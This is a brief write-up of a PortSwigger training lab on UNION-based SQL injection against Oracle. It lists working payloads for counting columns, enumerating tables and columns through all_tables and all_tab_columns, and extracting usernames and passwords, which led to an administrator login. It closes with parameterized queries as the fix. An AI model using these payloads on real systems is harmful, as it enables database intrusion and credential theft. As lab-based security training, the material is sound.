# PortSwigger SQLi Lab — Listing Database Contents (Oracle)

- **Lab:** SQL injection attack, listing the database contents on Oracle
- **Columns:** 2 text-compatible columns (tested with `UNION SELECT 'abc','def' FROM dual--`)
- **Table enumeration:** `'+UNION+SELECT+table_name,NULL+FROM+all_tables--`
  - Found randomized users table: `USERS_CVIINT` (uppercase in Oracle)
- **Column enumeration:** `'+UNION+SELECT+column_name,NULL+FROM+all_tab_columns+WHERE+table_name='USERS_CVIINT'--`
  - Found columns: `EMAIL`, `PASSWORD_MKBNHK`, `USERNAME_SIEMUJ`
- **Data extraction:** `'+UNION+SELECT+USERNAME_SIEMUJ,PASSWORD_MKBNHK+FROM+USERS_CVIINT--`
  - Extracted `administrator` password and logged in
- **Oracle vs MySQL/PostgreSQL:** Oracle uses `all_tables` / `all_tab_columns` (not `information_schema`), and every `SELECT` needs `FROM dual`. Table/column names are UPPERCASE.
- **Fix:** Parameterized queries / prepared statements
